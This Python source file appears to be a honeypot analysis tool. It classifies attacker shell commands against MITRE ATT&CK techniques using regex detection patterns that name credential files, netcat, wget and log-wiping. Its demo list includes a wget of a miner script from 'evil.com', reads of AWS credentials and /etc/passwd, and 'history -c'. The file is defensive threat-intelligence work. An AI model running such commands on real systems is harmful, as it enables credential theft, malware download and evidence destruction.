"""MITRE ATT&CK TTP Classification and Threat Intelligence Analysis.

Maps raw terminal commands, scripts, and session artifacts to MITRE ATT&CK Enterprise
Tactics and Techniques, computing statistical yield and kill-chain coverage.
"""

from __future__ import annotations
import re
import sqlite3
from typing import Dict, List, Any, Optional
from collections import Counter


MITRE_MATRIX: Dict[str, Dict[str, Any]] = {
    "T1082": {
        "name": "System Information Discovery",
        "tactic": "Discovery",
        "patterns": [
            re.compile(r"\buname\b", re.I),
            re.compile(r"/proc/version", re.I),
            re.compile(r"/proc/cpuinfo", re.I),
            re.compile(r"\bhostname\b", re.I),
            re.compile(r"/etc/os-release", re.I),
            re.compile(r"/etc/issue", re.I),
            re.compile(r"\buptime\b", re.I),
            re.compile(r"\bdmesg\b", re.I),
        ]
    },
    "T1083": {
        "name": "File and Directory Discovery",
        "tactic": "Discovery",
        "patterns": [
            re.compile(r"\bls\b", re.I),
            re.compile(r"\bdir\b", re.I),
            re.compile(r"\bfind\b", re.I),
            re.compile(r"\bpwd\b", re.I),
            re.compile(r"\btree\b", re.I),
            re.compile(r"\blocate\b", re.I),
        ]
    },
    "T1087": {
        "name": "Account Discovery",
        "tactic": "Discovery",
        "patterns": [
            re.compile(r"\bwhoami\b", re.I),
            re.compile(r"\bid\b", re.I),
            re.compile(r"/etc/passwd", re.I),
            re.compile(r"\bw\b\s*", re.I),
            re.compile(r"\bwho\b", re.I),
            re.compile(r"\blast\b", re.I),
            re.compile(r"\bgroups\b", re.I),
        ]
    },
    "T1057": {
        "name": "Process Discovery",
        "tactic": "Discovery",
        "patterns": [
            re.compile(r"\bps\b", re.I),
            re.compile(r"\btop\b", re.I),
            re.compile(r"\bhtop\b", re.I),
            re.compile(r"\bpstree\b", re.I),
            re.compile(r"\bpgrep\b", re.I),
        ]
    },
    "T1046": {
        "name": "Network Service Discovery",
        "tactic": "Discovery",
        "patterns": [
            re.compile(r"\bnetstat\b", re.I),
            re.compile(r"\bss\b", re.I),
            re.compile(r"\blsof\b", re.I),
            re.compile(r"\bnmap\b", re.I),
            re.compile(r"\barp\b", re.I),
        ]
    },
    "T1016": {
        "name": "System Network Configuration Discovery",
        "tactic": "Discovery",
        "patterns": [
            re.compile(r"\bifconfig\b", re.I),
            re.compile(r"\bip\s+(a|addr|link|route)\b", re.I),
            re.compile(r"/etc/resolv\.conf", re.I),
            re.compile(r"/etc/hosts", re.I),
            re.compile(r"\broute\b", re.I),
        ]
    },
    "T1059": {
        "name": "Command and Scripting Interpreter",
        "tactic": "Execution",
        "patterns": [
            re.compile(r"\b(bash|sh|zsh|dash)\b", re.I),
            re.compile(r"\bpython[23]?\b", re.I),
            re.compile(r"\bperl\b", re.I),
            re.compile(r"\bphp\b", re.I),
            re.compile(r"\bsh\s+-c\b", re.I),
        ]
    },
    "T1548": {
        "name": "Abuse Elevation Control Mechanism",
        "tactic": "Privilege Escalation",
        "patterns": [
            re.compile(r"\bsudo\b", re.I),
            re.compile(r"\bsu\b\s+", re.I),
            re.compile(r"\bpkexec\b", re.I),
            re.compile(r"find\s+.*-perm\s+-4000", re.I),
            re.compile(r"/etc/sudoers", re.I),
        ]
    },
    "T1105": {
        "name": "Ingress Tool Transfer",
        "tactic": "Command and Control",
        "patterns": [
            re.compile(r"\bwget\b", re.I),
            re.compile(r"\bcurl\b", re.I),
            re.compile(r"\btftp\b", re.I),
            re.compile(r"\bftp\b", re.I),
            re.compile(r"\bscp\b", re.I),
            re.compile(r"\bnc\b|\bnetcat\b", re.I),
        ]
    },
    "T1552": {
        "name": "Unsecured Credentials",
        "tactic": "Credential Access",
        "patterns": [
            re.compile(r"/etc/shadow", re.I),
            re.compile(r"\.aws/credentials", re.I),
            re.compile(r"id_rsa", re.I),
            re.compile(r"\.env\b", re.I),
            re.compile(r"\.bash_history", re.I),
            re.compile(r"passw(or)?d", re.I),
        ]
    },
    "T1070": {
        "name": "Indicator Removal on Host",
        "tactic": "Defense Evasion",
        "patterns": [
            re.compile(r"history\s+-c", re.I),
            re.compile(r"rm\s+(-rf|-r|-f)?\s+/var/log", re.I),
            re.compile(r"unset\s+HISTFILE", re.I),
            re.compile(r"shred\b", re.I),
        ]
    },
    "T1053": {
        "name": "Scheduled Task/Job",
        "tactic": "Persistence",
        "patterns": [
            re.compile(r"\bcrontab\b", re.I),
            re.compile(r"/etc/cron", re.I),
            re.compile(r"\bat\b\s+", re.I),
            re.compile(r"systemd-run\b", re.I),
        ]
    },
    "T1005": {
        "name": "Data from Local System",
        "tactic": "Collection",
        "patterns": [
            re.compile(r"\.csv\b", re.I),
            re.compile(r"\.sql\b", re.I),
            re.compile(r"\.tar(\.gz)?\b", re.I),
            re.compile(r"\.zip\b", re.I),
            re.compile(r"\btar\s+[c-]", re.I),
        ]
    },
}


class TTPClassifier:
    """Classifies terminal commands into MITRE ATT&CK Techniques and Tactics."""

    def __init__(self):
        self.matrix = MITRE_MATRIX

    def classify_command(self, command: str) -> List[Dict[str, str]]:
        """Identify matching MITRE ATT&CK techniques for a single command."""
        matches = []
        clean = command.strip()

        for tech_id, details in self.matrix.items():
            for pat in details["patterns"]:
                if pat.search(clean):
                    matches.append({
                        "technique_id": tech_id,
                        "technique_name": details["name"],
                        "tactic": details["tactic"],
                    })
                    break  # One match per technique is sufficient
        return matches

    def analyze_session(self, commands: List[str]) -> Dict[str, Any]:
        """Analyze an entire attacker session history."""
        seen_techniques: Dict[str, Dict[str, Any]] = {}
        tactics_counter: Counter = Counter()

        for cmd in commands:
            matches = self.classify_command(cmd)
            for m in matches:
                tid = m["technique_id"]
                if tid not in seen_techniques:
                    seen_techniques[tid] = {
                        "id": tid,
                        "name": m["technique_name"],
                        "tactic": m["tactic"],
                        "count": 0,
                    }
                seen_techniques[tid]["count"] += 1
                tactics_counter[m["tactic"]] += 1

        return {
            "total_commands": len(commands),
            "unique_ttps_count": len(seen_techniques),
            "techniques": list(seen_techniques.values()),
            "tactics_breakdown": dict(tactics_counter),
        }

    def analyze_database(self, db_path: str = "data/honeypot.db") -> Dict[str, Any]:
        """Aggregate TTP statistics across all logged honeypot sessions."""
        try:
            conn = sqlite3.connect(db_path)
            c = conn.cursor()
            c.execute("SELECT session_id, command FROM commands ORDER BY id ASC")
            rows = c.fetchall()
            conn.close()
        except Exception:
            return {"error": "Failed to read database or no records found"}

        session_commands: Dict[str, List[str]] = {}
        for sess_id, cmd in rows:
            if sess_id not in session_commands:
                session_commands[sess_id] = []
            session_commands[sess_id].append(cmd)

        all_techniques: Counter = Counter()
        all_tactics: Counter = Counter()

        for cmds in session_commands.values():
            sess_report = self.analyze_session(cmds)
            for t in sess_report["techniques"]:
                all_techniques[f"{t['id']} - {t['name']}"] += t["count"]
            for tactic, count in sess_report["tactics_breakdown"].items():
                all_tactics[tactic] += count

        return {
            "total_sessions": len(session_commands),
            "total_commands": len(rows),
            "top_techniques": dict(all_techniques.most_common(10)),
            "tactics_distribution": dict(all_tactics),
        }


if __name__ == "__main__":
    classifier = TTPClassifier()
    sample_cmds = [
        "uname -a",
        "whoami",
        "cat /etc/passwd",
        "sudo -l",
        "wget http://evil.com/miner.sh",
        "cat /root/.aws/credentials",
        "history -c",
    ]
    print("[+] Analyzing Sample Commands:")
    report = classifier.analyze_session(sample_cmds)
    for t in report["techniques"]:
        print(f"  [{t['id']}] {t['name']} -> Tactic: {t['tactic']} (Hit: {t['count']})")
